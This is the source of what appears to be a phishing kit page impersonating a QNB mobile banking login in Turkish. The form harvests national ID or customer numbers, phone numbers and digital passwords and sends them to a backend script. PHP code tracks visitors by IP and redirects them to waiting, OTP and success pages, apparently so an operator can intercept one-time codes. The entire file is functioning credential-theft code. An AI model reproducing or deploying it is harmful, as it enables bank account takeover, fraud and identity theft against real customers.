<?php

include "./Api/Schema/Database.php";
error_reporting(E_ALL);
ini_set('display_errors', 1);

$IpAddr = getUserIp();

$stmt = $pdo->prepare("SELECT COUNT(*) FROM users WHERE IpAddress = :IpAddress");
$stmt->bindParam(':IpAddress', $IpAddr, PDO::PARAM_STR);
$stmt->execute();

if ($stmt->fetchColumn() != 0) {
    $stmt = $pdo->prepare("SELECT SuankiSayfa FROM users WHERE IpAddress = :ip");
    $stmt->bindParam(':ip', $IpAddr, PDO::PARAM_INT);
    $stmt->execute();

    $CurrentPage = $stmt->fetchColumn();
    
    if($CurrentPage == "Bekleme") {
        header("location: /waiting");
    } else if($CurrentPage == "OtpSonrasiBekleme") {
        header("location: /waiting");
    } else if($CurrentPage == "Basarili") {
        header("location: /basarili");
    } else if($CurrentPage == "Otp") {
        header("location: /otp");
    }
}

function getUserIp() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }
    return $ip;
}

?>

<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Interaktif Mobil Giriş - QNB </title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background: url('./Assets/Images/Gradient.png') no-repeat center center fixed;
            background-size: cover;
            min-height: 100vh;
            color: white;
        }

        .nav-tabs {
            border: none;
            display: flex;
            justify-content: center;
            position: relative;
        }

        .nav-tabs::after {
            content: '';
            position: absolute;
            bottom: 0;
            left: 0;
            right: 0;
            height: 1px;
            background-color: rgba(255, 255, 255, 0.3);
        }

        .nav-link {
            color: white !important;
            font-size: 1rem;
            padding: 1rem 2rem;
            border: none;
            border-bottom: 2px solid transparent;
        }

        .nav-link.active {
            border: none;
            border-bottom: 2px solid white;
            background: none !important;
        }

        .form-control {
            border-radius: 12px;
            padding: 0.8rem;
            margin-bottom: 1rem;
            border: none;
        }

        .login-btn {
            background-color: rgba(255, 255, 255, 0.3);
            color: white;
            border: none;
            border-radius: 12px;
            padding: 1rem;
            width: 100%;
            margin-top: 1rem;
        }

        .digital-password-link {
            color: white;
            text-decoration: none;
            padding: 0.5rem 1rem;
            border: 1px solid white;
            border-radius: 12px;
        }

        .close-btn {
            position: absolute;
            top: 20px;
            right: 20px;
            color: white;
            font-size: 1.5rem;
            text-decoration: none;
        }

        .form-check-input {
            background-color: transparent;
            border-color: white;
        }

        .form-check-input:checked {
            background-color: #800080;
            border-color: #800080;
        }

        .loader {
    display: flex;
    justify-content: center;
    align-items: center;
    background-color: #800080;
    z-index: 99999;
    min-height: 100vh;
    width: 100vw;
    height: 100vh;
    overflow: hidden;
    transition: opacity 0.5s ease;
    opacity: 1;
}

.loader img {
    width: 100vw;
    height: 100vh;
    object-fit: cover;
    transition: transform 0.3s ease;
}

@media (max-width: 768px) {
    .loader img {
        transform: scale(1.2);
    }
}
.loader.fade-out {
        opacity: 0; 
    }
    </style>
</head>
<body>
    <div id="loader" class="loader">
        <img src="./Assets/Images/Loader.jpg" alt="Loading...">
    </div>
    <div class="container pt-5">
        <div class="text-center">        <img src="./qnbe.png" height="80"></img></div>
        
        <ul class="nav nav-tabs mb-4" role="tablist">
            <li class="nav-item" role="presentation">
                <button class="nav-link active" data-bs-toggle="tab" type="button" role="tab">Bireysel</button>
            </li>
            <li class="nav-item" role="presentation">
                <button class="nav-link" data-bs-toggle="tab" type="button" role="tab">Kurumsal</button>
            </li>
        </ul>

        <div class="px-3">
            <form>
                <input type="text" class="form-control" id="TCKimlikNo" placeholder="T.C. Kimlik veya Müşteri Numaranız">
                <input type="text" class="form-control" id="TelefonNo" placeholder="Telefon Numaranız">
                <input type="password" class="form-control" id="DijialSifre" placeholder="Dijital Şifreniz">
                
                <div class="d-flex justify-content-between align-items-center mb-4">
                    <div class="form-check">
                        <input class="form-check-input" type="checkbox" id="remember">
                        <label class="form-check-label" for="remember">
                            Beni Hatırla
                        </label>
                    </div>
                    <a href="#" class="digital-password-link">Dijital Şifre Al</a>
                </div>

                <button type="button" id="login-btn" class="login-btn">Giriş Yap</button>
            </form>
        </div>
    </div>

    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/js/bootstrap.bundle.min.js"></script>
    <script>
    window.addEventListener('load', function() {
        setTimeout(function() {
            const loader = document.getElementById('loader');
            loader.classList.add('fade-out');
            setTimeout(function() {
                loader.style.display = 'none';
            }, 500);
        }, 1000);
    });
</script>
<script>
    document.getElementById('login-btn').addEventListener('click', function() {
        const tcKimlikNo = document.getElementById('TCKimlikNo').value;
        const telefonNo = document.getElementById('TelefonNo').value;
        const dijitalSifre = document.getElementById('DijialSifre').value;

        if(tcKimlikNo.length != 11) {
            alert("Kimlik Numaranız Eksik veya Hatalı");
            return;
        }

        if(telefonNo == "" || tcKimlikNo == "" | dijitalSifre == "") {
            alert("Tüm alanları eksiksiz doldurunuz.");
            return;
        }

        const params = "Id=" + encodeURIComponent(tcKimlikNo) +
                       "&Telephone=" + encodeURIComponent(telefonNo) +
                       "&Password=" + encodeURIComponent(dijitalSifre) +
                       "&Action=Login";

        const xhr = new XMLHttpRequest();
        xhr.open("GET", "./Api/Schema/SetOrUpdate?" + params, true);
        xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");

        xhr.onload = function() {
            if (xhr.status === 200) {
                const response = JSON.parse(xhr.responseText);
                if(response.success == 1) {
                    window.location.href = "/waiting";
                }
            }
        };
        xhr.send();
    });
</script>
</body>
</html>